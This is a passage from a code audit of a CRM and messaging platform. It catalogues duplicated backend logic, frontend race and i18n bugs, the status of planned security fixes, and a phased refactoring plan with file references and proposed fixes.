3. `FilterUsersWhoCanSeeContact`: `internal/handlers/message_audience.go:23-80`

**What differs.** The WebSocket audience also grants `conversations.assignee_id` and looks only at the latest open conversation. The two SQL scopes do neither.

**Consolidation.** One definition in `contactquery`, exposed both as a SQL predicate (for lists and loads) and as "who can see contact X" (for broadcasts). Add a parity test that runs both on the same fixtures.

---

## DUP-09: Several filter languages
**Severity:** Medium · **Status:** Confirmed (widget limitation: Suspected)

**Shared, and good.** The `contactquery` AST is used by segments, automation, chatbot CRM condition, campaign audience, search, `deals/query` and `call_matcher`.

**Separate languages:**
- widgets: `FilterInput` + `buildFilterSQL` over a column allowlist (`internal/handlers/widgets.go:1251-1610`)
- `deals.BoardFilter` (`internal/deals/board.go:124`)
- `reports.Viewer.SeesEveryone`, with its own scoping rather than S9
- chatbot `expr` conditions (`chatbot_graph_runner.go:601`)
- templating `{{if}}`
- IVR conditions

**Risk.** Dashboard widgets on contacts can't filter by tags, custom fields or lifecycle stage, while segments can. Every filter language has its own permission scoping.

**Consolidation.** Compile widget contact filters through `contactquery`, and move `BoardFilter` onto it. Use a single expression language (expr-lang) for conditions in chatbot, IVR and templating `{{if}}`.

---

## DUP-10: Three date-range parsers
**Severity:** Medium · **Status:** Confirmed
**Related bug:** COR-12.
**Where:** `parseDateRange` (org timezone, `helpers.go:128`), `parseDateParam` (UTC, `helpers.go:78`), `optionalDateArg` (UTC, `deals.go:494`); plus two `endOfDay` helpers (`helpers.endOfDay`, `reports.endOfDay`).

**Consolidation.** One `DateRange(r, loc)` in `internal/schedule`, calendar-based.

---

## DUP-11: Four mechanisms for idle chats, and eight places that end a chatbot session
**Severity:** Medium · **Status:** Confirmed
**Related bugs:** COR-20, COR-21, COR-22.

**Idle mechanisms:**
1. SLA client inactivity (`sla_processor.go:535-657`)
2. `TimeoutStaleChatSessions` (`chatbot_processor.go:1751`)
3. Automation trigger `time.no_customer_reply`
4. `conversation_idle_sweep` (`jobs.go:117`)

`SLAProcessor.Start` (`sla_processor.go:30-57`) is dead code.

**Places that end a session**, each with different side effects (contact tracking cleared or not, event emitted or not):
- `lifecycle.go:432`
- `conversation/service.go:547`
- `merge.go:524`
- `agent_transfers.go:536, 1190`
- `chatbot_processor.go:759, 1724, 1787`
- the graph runner

**Consolidation.**
- A `chatbot.Sessions` service with `End(id, status, reason)` that clears contact tracking and emits an event every time.
- One idle job that reads per-account settings correctly.
- Delete `SLAProcessor.Start` / `Stop`.

---

## DUP-12: Transfers are only partly extracted into a service
**Severity:** Medium · **Status:** Confirmed
**Related bug:** SEC-11.

**What's in the service.** `transfers.Service` covers PickNext, ReturnToQueue, Resume and Expire, with the advisory lock.

**What's still in the handlers:**
- **Create** at four sites: `agent_transfers.go:495, 1229, 1278, 1339`. The HTTP create (`:495-546`) bypasses `saveAndFinalizeTransfer` and repeats the session cancel.
- **Assign** (`:695-845`) is still in handlers, with no lock and no transaction.
- **Expire** is implemented four times: `sla_processor.go:164` (no lock), `lifecycle.go:443` (no mirror), `merge.go:504`, and `Service.Expire`.
- In-flight cleanup is duplicated: `lifecycle.endWorkInFlight` (`:417-455`) vs `merge.go:490-530`.

**Consolidation.** Move Create, Assign and Expire into `transfers.Service`, using `PublishTx`. SLA, lifecycle and merge call it. One `endWorkInFlight`.

---

## DUP-13: Real-time and queue plumbing are doubled
**Severity:** Medium · **Status:** Confirmed
**Related bugs:** SEC-28, COR-36.
**Where:**
- Direct `BroadcastToOrg` at about 18 sites. The transfer payload carries contact name, phone and notes org-wide (`agent_transfers.go:1075-1106`). This runs alongside the relay's ID-only typed events (`crm_events.go:395`).
- Campaign stats use a separate Redis pub/sub (`internal/queue/pubsub.go:77`).
- Two Redis-stream consumer-group implementations with different reclaim logic: `queue/redis.go:131-245` (XClaim) and `automation/consumer.go:68-175` (XAutoClaim).

**Consolidation.**
- Real-time updates come only from the relay, as typed ID-only events.
- Campaign progress becomes events too.
- One consumer-group helper.

---

## DUP-14: Three event catalogs
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/crmevents/catalog.go` (has the `Automatable` flag), `internal/automation/catalog.go` triggers (`:45`), and `internal/handlers/webhooks.go:56` labels.

**Consolidation.** `crmevents/catalog.go` is the only catalog. Automation triggers and webhook labels are derived from it.

---

## DUP-15: Three condition evaluators (backend, preview, and an unused third)
**Severity:** High · **Status:** Confirmed
**Related bug:** SEC-21.
**Where:**
- **Backend:** expr-lang (`internal/handlers/chatbot_graph_runner.go:601`). The environment is the CRM namespace plus session data, and unknown identifiers resolve to nil.
- **Preview:** regex-to-JS plus `new Function` (`frontend/src/composables/useFlowGraphSimulation.ts:655`).
- **Third:** `frontend/src/composables/useConditionEvaluator.ts`, an AST-based evaluator. It is used only by `useFlowSimulation.ts`, which is **dead**: it is exported from `composables/index.ts:10` and nothing imports it.

**How the preview disagrees with the backend:**
- There is no `contact.*` namespace.
- Unknown identifiers throw, which yields false. Backend `status != "active"` is true, but the preview says false.
- `a contains "x"` becomes `a .includes "x"`, a syntax error, so false.
- `in`, `matches` and `??` aren't supported.

**Consolidation.**
- Delete `useFlowSimulation.ts` and `useConditionEvaluator.ts`.
- Evaluate preview conditions through a backend endpoint (`POST /api/flows/evaluate` with expression and sample context), or port to a sandboxed parser compatible with expr-lang.

---

## DUP-16: Preview business hours disagree with the runtime
**Severity:** Medium · **Status:** Confirmed
**Where:** the preview is `useFlowGraphSimulation.ts:368-384` (browser local time, its own boundary and default rules such as 23:59 and `enabled`). The runtime uses `schedule.IsOpen` in the org timezone (`chatbot_graph_runner.go:645-666`), and so does IVR (`internal/calling/ivr.go:545`).

**Failure scenario.** An author in a different timezone from the org sees the opposite branch in the preview.

**Consolidation.** The preview asks the backend `schedule.IsOpen` (or receives the org's timezone and rules and uses a direct port of them).

---

## DUP-17: Two graph models and three executors
**Severity:** Medium · **Status:** Confirmed
**Where:**
- Automations use a nested step tree (`internal/automation/steps.go`, and the `flow.go` stepRunner with condition and wait).
- Chatbot and IVR share `internal/flowgraph` (nodes and edges), but each has its own executor: `runChatGraph`, and IVR in `internal/calling/ivr.go`.
- "Condition on contact" exists three times: the automation condition, chatbot `crm_condition`, and IVR `executeCRMCondition`. All three use `contactquery`, but each is wired up separately.

**What differs.**
- Waits exist only in automations, and messages and buttons only in flows.
- Run policies, loop protection and run history exist only in automations, so a chatbot `crm_action` node gets none of them.

**Consolidation.** At minimum, one shared "evaluate contact condition" and one shared "run CRM action with policy, Origin and history" used by all three executors. Longer term, consider one `flowgraph` executor with pluggable node types for chat, IVR and automation.

---

## DUP-18: Trigger and action catalogs are copied by hand between frontend and backend
**Severity:** Medium · **Status:** Confirmed
**Related bug:** COR-06.
**Where:**
- Trigger setting keys are listed in `frontend/src/components/automations/flow/triggers.ts`, `internal/automation/catalog.go` (ConfigKeys) and `internal/automation/match.go`. None of these is checked against the real event payloads.
- `frontend/src/components/crmactions/schema.ts` restates the required fields and choices of `crmactions.Validate` by hand (its header says it "mirrors" the backend). They match today, but nothing enforces it.

**Consolidation.** Serve the trigger and action field schema from the backend catalog (`GET /api/automations/catalog`), and render the builder from it. Add a backend test checking each trigger key against the payload of the event that publishes it.

---

## DUP-19: Retry classification is computed and never used
**Severity:** Low · **Status:** Confirmed
**Where:** `crmactions.Retryable` / `Permanent` and `IsRetryable` (`internal/crmactions/action.go:69`) are computed by every action. Automations, flows and keyword rules never retry.

**Consolidation.** Either wire them into the automation runner (retry retryable failures with backoff), or delete them.

---

## DUP-20: Preview placeholder rendering is a different template engine
**Severity:** Low · **Status:** Suspected
**Where:** `interpolate()` at `frontend/src/composables/useFlowGraphSimulation.ts:26` resolves only dotted paths. The backend `templating.Process` also handles loops and conditionals.

**Failure scenario.** The preview shows raw `{{#if}}` / `{{#each}}` text that the real bot would render.

**Consolidation.** Render preview messages through a backend endpoint that uses the same engine.

---

# Part 4: Frontend

All paths in this part are under `frontend/src`.

## Bugs

### FE-01: Switching chats quickly can show the wrong conversation
**Severity:** High · **Status:** Confirmed
**Where:** `views/inbox/InboxView.vue:1243-1270` (`selectContact`); `stores/contacts.ts:207` (`fetchContact`), `:222-241` (`fetchMessages`), `:243-265` (`fetchOlderMessages`).

**Problem.** `selectContact()` awaits `fetchContact(id)` and then `fetchMessages(id)`, with no request ID and no abort.

**Failure scenario.**
- The agent clicks A, then B, and A's response arrives last.
- B's header shows A's messages, or `currentContact` flips back to A while the URL says B. The agent can then reply into the wrong customer's thread.
- `fetchOlderMessages` can prepend A's older messages onto B's list.

**Fix.** Use an `AbortController` per selection, plus a "latest request ID" check before writing to the store. Ignore responses whose contact ID isn't the current one.

### FE-02: The live connection stops reconnecting once the access token expires
**Severity:** High · **Status:** ✔ Verified
**Where:** `services/api.ts:104-106` (skips refresh for every `/auth/*` URL); `/auth/ws-token` at `api.ts:154`, used at `components/layout/AppLayout.vue:94-101`; `/auth/switch-org` with an empty `catch {}` at `components/layout/OrganizationSwitcher.vue:94`.

**Problem.** The "don't refresh on auth endpoints" rule also catches `/auth/ws-token` and `/auth/switch-org`.

**Failure scenario.**
- After the access token expires, a socket drop makes every reconnect get a 401, return null and back off. The socket never recovers until some other API call happens to refresh the cookie, so an idle agent watching the inbox silently gets no live updates.
- Switching org after being idle does nothing and shows no error.

**Fix.** Skip refresh only for `/auth/login`, `/auth/refresh`, `/auth/register` and `/auth/logout`. Show an error in the org switcher.

### FE-03: Searches and paging can show stale results
**Severity:** High · **Status:** Confirmed
**Where:**
- `stores/contacts.ts:119` (`fetchContacts`)
- `stores/contacts.ts:178` (`loadMoreContacts`, which can append page 2 of the *old* search onto new results)
- `composables/useSearchPagination.ts` (all 9 consumers)
- contact pickers in `views/pipeline/PipelineBoardView.vue:228` and `views/tasks/TasksView.vue:110`

The only request guards in scope are in `components/dashboard/WidgetBuilder.vue:304` and `MediaViewerDialog.vue`.

**Failure scenario.** Typing "john" fast: the slower response for "jo" arrives last and overwrites the results for "john".

**Fix.** Request sequencing in the one shared list composable (FED-01), and in the shared `ContactPicker` (FED-04).

### FE-04: A reconnect clears the inbox filter
**Severity:** Medium · **Status:** Confirmed
**Where:** `services/websocket.ts:838-841` (`refreshStaleData`), `:819` (`onContactMerged`).

**Problem / Scenario.** Both call `fetchContacts()` with no params, which drops the store's `searchQuery`. After a reconnect the list shows unfiltered page 1 while the search box still shows the query.

**Fix.** Re-fetch with the store's current query, filter and page.

### FE-05: Editing a contact's fields moves it to the top of the inbox, and each event fetches the row twice
**Severity:** Medium · **Status:** Confirmed
**Where:** `stores/contacts.ts:150-171` (`refreshContactRow` always moves the row to the top), called for `contact_updated` and `conversation_updated` (`services/websocket.ts:313-322`); a second subscription at `views/inbox/InboxView.vue:1162-1167`.

**Failure scenario.** Editing a contact's fields makes it jump to the top of the inbox, and each update triggers two fetches.

**Fix.** Move a row to the top only on new-message events. Keep one subscription.

### FE-06: The unsaved-changes guard sends you to the wrong URL and doesn't cover closing the tab
**Severity:** Medium · **Status:** Confirmed
**Where:** `composables/useUnsavedChangesGuard.ts:39-41` (`window.location.href = to.fullPath`); router base at `router/index.ts:17` (`createWebHistory(normalizedBasePath)`).

**Problem / Scenario.**
- `fullPath` doesn't include the router base, so under `__BASE_PATH__`, clicking "Leave" goes to a 404.
- Even without a base path, it forces a full page reload, which drops the socket and all store state.
- There is no `beforeunload` handler, so closing or reloading the tab silently loses edits on all 10 detail views that use the guard.

**Fix.** Use `router.push(target)` after confirming, and add a `beforeunload` handler. Use the version in `AutomationDetailView` as the model (FED-07).

### FE-07: Several editors have no unsaved-changes guard
**Severity:** Medium · **Status:** Confirmed
**Where:**
- `views/chatbot/ChatbotFlowBuilderView.vue:95, 651` tracks `hasUnsavedChanges`, but only checks it on its own Cancel button. Sidebar navigation, browser back and tab close all discard the flow.
- `IVRFlowEditorView.vue`, `SettingsView.vue`, `ChatbotSettingsView.vue`, `SSOSettingsView.vue` and `ProfileView.vue` have no guard at all.

**Failure scenario.** An admin spends 20 minutes on a chatbot flow, clicks a sidebar link, and loses everything.

**Fix.** Use the shared guard (FED-07) in all of these.

### FE-08: Whether a user can assign chats is decided by role name, not permission
**Severity:** Medium · **Status:** Confirmed
**Where:** `views/inbox/InboxView.vue:927-942` (`canAssignContacts` checks `'admin'` / `'manager'` and reads `localStorage` directly). Compare `components/shared/AssignmentControl.vue:56` (`hasPermission('chat.assign','write')`) and the comment in `AgentTransfersView.vue:55` saying not to hard-code role names.

**Failure scenario.** A custom role that has the assign permission can't assign. A role named "manager" without the permission gets the UI anyway; whether the backend then refuses needs confirming.

**Fix.** Use `hasPermission`, and confirm the backend enforces it (SEC-15).

### FE-09: The previous user's data stays in memory after logout
**Severity:** Medium · **Status:** Confirmed
**Where:** `components/layout/AppLayout.vue:221-224` (logout then `router.push('/login')`), `stores/auth.ts:88` (`clearAuth` resets no Pinia store).

**Failure scenario.** Contacts, messages, transfers, notifications and navBadges from the previous user stay in memory. The next user who logs in on the same tab sees them until each store re-fetches.

**Fix.** Reset all stores on logout (`pinia._s.forEach(s => s.$reset())`, or a reset action on each store), or do a full reload to `/login`.

### FE-10: Other open tabs keep working against the old org after a switch
**Severity:** Medium · **Status:** Confirmed
**Where:** `stores/auth.ts:174-178`. There is no `storage` event listener anywhere.

**Problem / Scenario.** Switching org rotates the shared cookie and `selected_organization_id`, but only the active tab reloads. Other tabs still show org A's records, while their requests now carry org B's token and header. Edits made there can land in the wrong org.

**Fix.** Listen for `storage` events (or use a `BroadcastChannel`) and reload other tabs when the org changes.

### FE-11: CRM report deal totals are always shown in USD, and bad currency codes crash formatting
**Severity:** Medium · **Status:** Confirmed
**Where:** `views/analytics/CrmReportsView.vue:126-130` (`currency: 'USD'`); all `money()` helpers (see FED-03).

**Problem / Scenario.**
- An org selling in PKR or EUR sees "$" totals on the report, while the pipeline board shows the right currency.
- `Intl.NumberFormat` throws on an invalid currency code, and no `money()` helper catches it, so one bad value breaks the whole view.

**Fix.** Use the pipeline's or deal's currency, and wrap the formatter in a try/catch with a fallback. One `formatMoney` (FED-03).

### FE-12: Media upload skips the shared API client
**Severity:** Medium · **Status:** Confirmed
**Where:** `views/inbox/InboxView.vue:2430-2440` (raw `fetch`). Compare `services/api.ts:1036, 1129`, which already do multipart uploads through axios.

**Problem / Scenario.**
- After the token expires, media sends fail while text sends work, because raw `fetch` skips the 401 refresh.
- `response.json()` on an HTML 413 or 502 error page throws a `SyntaxError`, so the user sees a confusing error instead of "file too large".

**Fix.** Upload through `api.ts`.

### FE-13: `myTransfers` in the transfers store is always empty
**Severity:** Low · **Status:** Confirmed
**Where:** `stores/transfers.ts:95` reads `localStorage.getItem('user_id')`, which nothing ever sets. It's unused, because `AgentTransfersView` computes its own.

**Fix.** Delete it.

### FE-14: The WebSocket topic subscriptions aren't reference-counted
**Severity:** Low · **Status:** Confirmed
**Where:** `services/websocket.ts:775-789` (`subscribeTopics`), `:218` (`disconnect`).

**Problem / Scenario.**
- A second subscriber to the same topic gets a no-op unsubscribe, and the first subscriber's unsubscribe drops the topic for both. One component unmounting silently stops another component's live updates.
- `disconnect()` doesn't clear `topics` or `listeners`, so the next session resubscribes the previous user's topics.

**Fix.** Keep a reference count per topic, and clear everything on disconnect.

### FE-15: Logout after a failed token refresh leaves the org override behind
**Severity:** Low · **Status:** Confirmed
**Where:** `services/api.ts:139-143` clears `user` but not `selected_organization_id`. That is exactly the leak `clearAuth` (`stores/auth.ts:104-106`) was written to prevent.

**Fix.** Call `clearAuth()` there.

### FE-16: TURN servers stay off for the whole session after one failure
**Severity:** Low · **Status:** Confirmed
**Where:** `stores/calling.ts:143-158`.

**Problem / Scenario.** ICE servers are cached for the session, and `[]` is cached on failure. One transient error disables TURN until a reload, so calls from behind NAT fail. Time-limited TURN credentials also go stale.

**Fix.** Don't cache failures. Cache successes only until the credentials' TTL expires.

## Duplication and consolidation

### FED-01: Five overlapping list-state composables, mostly unused
**Severity:** Medium · **Status:** Confirmed
**Where:**
- `composables/usePagination.ts` (217 lines): only `getPageNumbers` is used, by `PaginationControls.vue`.
- `useListViewState`: used only by `ContactsModuleView`.
- `useSearchPagination`: 9 settings views.
- `useCrudState`: 3 views. It returns its own `searchQuery`, which duplicates the pagination one.
- Hand-rolled page and search refs: `CallLogsView`, `AIContextsView`, `ChatbotFlowsView`, `AuditLogsView`, `CustomActionsView`, `TeamsView`, `WebhooksView`.

**Consolidation.** Settle on one `useListViewState` that keeps state in the URL and has built-in debounce and request sequencing. That single change also fixes FE-03. Delete the unused parts of `usePagination`.

### FED-02: Two date formatters with copied presets, plus about 50 inline locale calls
**Severity:** High · **Status:** Confirmed
**Where:**
- `lib/utils.ts:30-71` (module-global and not reactive; used by about 24 files)
- `composables/useFormatters.ts` (reactive; used only by `HomeView`)

Both define `DATE_STYLES`. About 50 inline `toLocale*` calls across 9 files hard-code `'en-US'` and ignore the org's timezone, for example `InboxView.vue:2085-2116`, `ConversationNotes.vue:158`, `AgentAnalyticsView.vue:185` and `MetaInsightsView.vue:595-612`.

**Problem.** Dates show in US format and the browser's timezone, regardless of the user's language and the org's timezone. Changing the language doesn't update dates rendered through `lib/utils.ts`.

**Consolidation.** `useFormatters` becomes the only formatter, reactive to locale and org timezone. Delete the copies in `lib/utils.ts`, and replace the inline calls.

### FED-03: Currency, duration and value formatting are repeated
**Severity:** Medium · **Status:** Confirmed
**Where:**
- `money()` appears in `CrmReportsView:126`, `PipelineBoardView:271`, `DealCard:20`, `DealDetailSheet:141`, `ContactProfileView:313` and `MetaInsightsView:606`, while `components/dashboard/widgetFormat.ts:38` already has `formatMoney`.
- `formatDuration` is identical in `CallLogsView:163` and `CallTransfersView:74`.
- `formatValue` appears three times: `AuditLogDetailView:58`, `MetadataSection:31`, `AuditLogPanel:27`.

**Consolidation.** Move all of these into `useFormatters`, with safe currency handling (FE-11).

### FED-04: The contact picker is built three times
**Severity:** Medium · **Status:** Confirmed
**Where:** `views/pipeline/PipelineBoardView.vue:225-243`, `views/tasks/TasksView.vue:107-125`, and automations `TestPanel.vue:52`.

**Consolidation.** A shared `ContactPicker` component, which is also where the race in FE-03 gets fixed once.

### FED-05: The tag multi-select is built three times
**Severity:** Medium · **Status:** Confirmed
**Where:** `ContactInfoPanel.vue:225`, `CreateContactDialog.vue:149`, and the inbox tag filter at `InboxView.vue:979`.

**Consolidation.** A shared `TagPicker`.

### FED-06: Navigation is defined twice, and the copies have already drifted
**Severity:** Medium · **Status:** Confirmed
**Where:** `router/index.ts:462-510` (`navigationOrder`, with the comment "matches AppLayout.vue") and `components/layout/navigation.ts`. Audit logs are missing from the router copy.

**Failure scenario.** A user whose only permission is audit logs is sent to the wrong "first accessible route" after login.

**Consolidation.** Derive `getFirstAccessibleRoute` from `navigation.ts`.

### FED-07: The unsaved-changes guard is implemented three ways
**Severity:** Medium · **Status:** Confirmed
**Where:**
- `useUnsavedChangesGuard`
- `AutomationDetailView.vue:620-655` (its own `onBeforeRouteLeave` plus `beforeunload`)
- `ChatbotFlowBuilderView`'s dialog that only fires on Cancel

**Consolidation.** The automation version is the most complete. Fold it into the composable, which fixes FE-06, and use that everywhere, which fixes FE-07.

### FED-08: API responses are unwrapped by hand in 72 places
**Severity:** Medium · **Status:** Confirmed
**Where:** 72 sites use `response.data.data || response.data`, `(envelope as any)?.data ?? envelope` and similar, even though `lib/api-utils.ts` (`unwrapResponse` / `unwrapListResponse`) exists and already has 44 users.

**Risk.** Each hand-written unwrap handles errors and empty data slightly differently, and `as any` hides type errors.

**Consolidation.** Have `api.ts` return already-unwrapped, typed data, or use `unwrapResponse` everywhere.

### FED-09: Types are redefined in views instead of living in `types/`
**Severity:** Low · **Status:** Confirmed
**Where:** `types/` holds only `flow-preview.ts`. Copies:
- `WhatsAppAccount` ×4: `AccountsView:39`, `AccountDetailView:50`, `TemplatesView:23`, `TemplateDetailView:53`
- `Template` ×3
- `Campaign` ×2: `CampaignsView:38`, `CampaignDetailView:82`
- `APIKey` ×2: `APIKeysView:20`, `APIKeyDetailView:27`
- `SSOProvider` ×2: `LoginView:16`, `SSOSettingsView:21`
- `Account` ×2

**Consolidation.** Move them into `types/` (ideally generated from the backend's Swagger spec; there is a `make swagger` target).

### FED-10: Small unused or ignored pieces
**Severity:** Low · **Status:** Confirmed
**Where:**
- `components/ui/empty-state/EmptyState.vue` has no consumers. Pages use DataTable's `empty-*` props, or about 26 hand-written `length === 0` blocks.
- Three views render raw `<TableRow>` instead of `DataTable`: `IVRFlowsView`, `AgentTransfersView`, `CampaignDetailView`.

**Consolidation.** Either use `EmptyState` for the hand-written blocks or delete it. Move the three views to `DataTable`.

## i18n / RTL

### I18N-01: Arabic never switches to right-to-left
**Severity:** High · **Status:** ✔ Verified
**Where:** `i18n/index.ts:84-91` (`setLocale` sets only `lang`, and only when the language changes, not on first load).

**Problem.** Nothing sets `dir="rtl"`, and there are zero `rtl:` variants in scope. The whole layout stays left-to-right in Arabic.

**Fix.** In `setLocale` *and* on startup, set `document.documentElement.dir = rtlLocales.includes(locale) ? 'rtl' : 'ltr'`.

### I18N-02: About 600 physical left/right classes would break once RTL is on
**Severity:** Medium · **Status:** Confirmed

**Counts in scope:**

| Class | Count |
|---|---|
| `mr-` | 278 |
| `ml-` | 77 |
| `pl-` / `pr-` | 48 |
| `left-` / `right-` | 89 |
| `text-left` / `text-right` | 104 |
| Logical classes already used (`ms-`, `ps-`, `start-`, …) | 179 |

**Worst examples:**
- `components/layout/AppLayout.vue:269, 311`: sidebar pinned `left-0`, collapse handle `-right-3`
- `components/ui/sheet/index.ts:21`: the sheet slides in from the left
- `SearchInput.vue:21, 25`: search icon `left-3` with `pl-9`
- `PaginationControls`: chevrons not mirrored
- Most `mr-` uses: `AgentTransfersView` (18), `CampaignDetailView` (14), `SettingsView` (13)

**Fix.** Replace with logical classes (`ms-/me-/ps-/pe-/start-/end-/text-start/text-end`) using a codemod. Mirror directional icons with `rtl:rotate-180`.

### I18N-03: About 1,200–1,500 translation keys missing per language
**Severity:** Medium · **Status:** Confirmed
**Where:** locale files under `i18n/`. English has 3,781 keys.

| Locale | Missing | Same as English (untranslated) | Extra keys |
|---|---|---|---|
| ar | 1,223 | 99 | 14 |
| pt | 1,212 | 149 | 0 |
| es | 1,517 | 136 | 2 |
| hi | 1,509 | 121 | 2 |
| ta | 1,509 | 130 | 2 |

The same groups are missing everywhere: `automations` 492, `dashboard` 234, `crmReports` 55, `pipeline` 45, `filters` 41, `contactFields` 39. For es, hi and ta, `accounts`, `campaigns` and `calling` are missing too. `fallbackLocale: 'en'` hides the gaps, so the newest modules show English inside every other language.

**Fix.** Push the missing keys through Crowdin (`crowdin.yml` exists). Add a CI check that fails when en has keys the other locales lack, or at least reports them.

### I18N-04: Hard-coded English strings
**Severity:** Medium · **Status:** Confirmed

**Counts:** about 17 literal toasts, about 23 literal placeholders and about 40 literal template strings.

**Worst examples:**
- `PaginationControls.vue:41` ("Showing X to Y of Z items") appears on every DataTable page.
- Toasts in `services/websocket.ts`: "Connection restored", "Permissions Updated", "New Transfer", and the "View" / "Accept" buttons.
- `AccountsView.vue:142-214`: the Facebook/WhatsApp connect flow.
- `ContactInfoPanel.vue:254, 279, 383, 417` ("Tags updated", "Contact Info", "No tags").
- `IVRNodeProperties.vue:95-110, 337-370` and `TemplateDetailView.vue:832-1125` (button type labels).
- Default props: `SearchInput.vue:11` ("Search..."), `TimezoneSelect.vue:38`, `HeaderMediaUpload.vue:24`.

**Fix.** Move them to `t()` keys. Add an ESLint rule (`@intlify/vue-i18n/no-raw-text`) to stop new ones.

---

# Part 5: Status of the plan's "fix-first" items

From `docs/feature-plans/10-system-integration.md`, checked against the code:

| Item | Status | Evidence |
|---|---|---|
| X1: server-side permission checks | **Fixed** | Every handler in the X1 files calls a permission check. Some handlers outside that list still miss one: SEC-11, SEC-15. |
| X2: webhook signing secret | **Fixed** | `cachedWebhook` keeps the secret. |
| X3 | Marked fixed, not re-checked | — |
| X4: contact creation through the lifecycle | **Partly unfixed** | The send-by-phone path still restores or duplicates contacts outside the lifecycle service (COR-18). |
| X5 | Marked fixed, not re-checked | — |
| X6 | **Fixed** | `worker.go:120` |
| X7: one active transfer per contact | **Fixed** | Unique index `idx_agent_transfers_one_active`, `postgres.go:342` |
| X8 | Marked fixed, not re-checked | — |
| X9: escaping in outbound calls | **Fixed for custom actions and IVR only** | `crmactions` `call_webhook` and chatbot API nodes are still unescaped (SEC-22). |
| X10 | **Fixed** | `to_jsonb` / `jsonb_build_array` |
| X11 | Marked fixed, not re-checked | — |
| X12: SSRF-safe IVR callback | **Fixed** for IVR | The template API's `http.Get` was missed (SEC-05). |
| X13, X14 | Marked fixed, not re-checked | — |
| S8: release user work | **Half done** | Runs on user delete and deactivate, but not on `RemoveOrganizationMember` (SEC-08). |
| S9: masking and visibility | **Not done** | The SLA escalation broadcast still sends contact name and phone to the whole org (SEC-28). |

---

# Part 6: Recommended plan

## Phase 1: security (do first)

| Order | Fix | IDs | Effort |
|---|---|---|---|
| 1 | Always require a webhook signature, with a fallback to the global secret | SEC-01, SEC-18 | S |
| 2 | Scope the SSO flow to its org, require verified email | SEC-02, SEC-25 | S–M |
| 3 | Token `typ` claims; refresh requires a JTI | SEC-03 | S |
| 4 | Real panic recovery | SEC-06 | S |
| 5 | goja interrupt and limits; remove the preview's `new Function` | SEC-20, SEC-21 | S |
| 6 | Invite tokens instead of the org-ID registration link | SEC-07 | M |
| 7 | `safehttp` for template media and SSO; blocklist ranges | SEC-05, SEC-24 | S |
| 8 | Bind API keys to their org | SEC-09 | S |
| 9 | `is_active`, membership-removal and super-admin cache checks | SEC-04, SEC-08, SEC-13 | S–M |
| 10 | Privilege-escalation guards (own role, other users' credentials) | SEC-10, SEC-12 | S |
| 11 | Missing permission and scope checks | SEC-11, SEC-14, SEC-15, SEC-16, SEC-17, SEC-26 | M |
| 12 | Escape modes for outbound calls; Gemini key in a header | SEC-22, SEC-23 | S–M |
| 13 | Rate limiter: trusted hops and atomic expire | SEC-19 | S |
| 14 | ID-only real-time payloads | SEC-28 | M |
| 15 | Remaining low items | SEC-27, SEC-29 to SEC-34 | S each |

## Phase 2: bugs that send messages or loop

| Order | Fix | IDs | Effort |
|---|---|---|---|
| 1 | Pass Origin through every service publish | COR-01, COR-35 | S–M |
| 2 | Reply window on `last_inbound_at`; agent chat checks the window | COR-02, COR-25 | S |
| 3 | Atomic campaign start, per-recipient claim, periodic reclaim | COR-03, COR-36 | M |
| 4 | Lock chatbot handling per contact; unique message ID and session | COR-04 | M |
| 5 | Per-sink delivery tracking in the relay, idempotent sinks | COR-05, COR-19 | M |
| 6 | Add the missing trigger payload keys, plus a catalog test | COR-06, DUP-18 | S |
| 7 | Time triggers: exclude handled subjects, claim before rate counting | COR-07 | S–M |
| 8 | Atomic run-policy claim; surface rule failures | COR-08, COR-09, COR-10 | M |
| 9 | Remove the duplicate `contact.created`; make `Resolve` transactional | COR-11 | S |
| 10 | Calling: transfer rollback, DTMF channel, max duration | COR-13, COR-14, COR-15 | M |
| 11 | Remaining correctness items | COR-12, COR-16, COR-17, COR-18, COR-20 to COR-24, COR-26 to COR-34, COR-37, COR-38 | S–M each |

## Phase 3: structural refactors (stop the duplication coming back)

| Priority | Refactor | Fixes | Effort |
|---|---|---|---|
| 1 | **A real `messaging.Service`** (policy, then persist in one transaction with `PublishTx(message.sent{sender_type})`, then transport). Every send path moves onto it, including campaigns, reactions and call permissions. | DUP-01, DUP-02, COR-02, COR-23 to COR-26, COR-33 to COR-35, COR-37 | L |
| 2 | **Escaping and context**: `crmactions.render` with escape modes; `executeConfiguredAPI` escapes; `safehttp` everywhere; `chatRunContext` uses `ctx.crm`; keyword, greeting and fallback bodies rendered | DUP-06, DUP-07, SEC-22, COR-27, COR-28 | S–M |
| 3 | **Events only from services, inside the transaction**: `customfields.SetValues` emits field and lifecycle events; tags and owner through `crmactions`; duplicate `contact.created` removed; transfer Create, Assign and Expire in `transfers.Service` | DUP-04, DUP-05, DUP-12, COR-11, COR-29, COR-30 | M |
| 4 | **One visibility predicate and one date-range parser** | DUP-08, DUP-10, SEC-15, COR-12, COR-31 | S–M |
| 5 | **A chatbot session service and one idle job**, reading per-account settings correctly | DUP-11, COR-20, COR-21, COR-22 | M |
| 6 | One condition engine (backend-evaluated previews); one catalog served to the frontend | DUP-15 to DUP-18, DUP-20 | M |
| 7 | Real-time updates only from the relay; one consumer-group helper; one event catalog | DUP-13, DUP-14 | M |
| 8 | Widget filters through `contactquery` | DUP-09 | M |
| 9 | Frontend: one list composable with request sequencing, `useFormatters`, `ContactPicker`, `TagPicker`, guard, navigation, typed API | FED-01 to FED-09, FE-03 | M |
| 10 | RTL `dir`, logical classes, translation catch-up, no-raw-text lint | I18N-01 to I18N-04 | M–L |

## Phase 4: frontend bugs

FE-01 and FE-02 first: an agent can reply to the wrong customer, and the inbox silently stops updating. Then FE-04 to FE-12, then FE-13 to FE-16.

## Safe deletions (can be done any time)

| Delete | Why |
|---|---|
| `internal/contactutil` (`GetOrCreateContact`, `FindContact`) | No callers, or replaced by `lifecycle.Resolve` |
| `DispatchWebhook`, `dispatchWebhookAsync` (`webhook_dispatch.go:66-120`) | Zero callers |
| `SLAProcessor.Start` / `Stop` (`sla_processor.go:30-57`) | Dead; the scheduler runs SLA |
| `template_engine.go` | Pure alias shim |
| The contacts entry in `importConfigs` (`import_export.go:133-143`) | Never reached |
| `messaging.MissingParams` | Unless callers start passing params (COR-37) |
| `crmactions.Retryable` / `Permanent` / `IsRetryable` | Unless retries get wired up (DUP-19) |
| `frontend/src/composables/useFlowSimulation.ts`, `useConditionEvaluator.ts` | Nothing imports them |
| Unused parts of `usePagination.ts` | Only `getPageNumbers` is used |
| `components/ui/empty-state/EmptyState.vue` | No consumers (or start using it) |
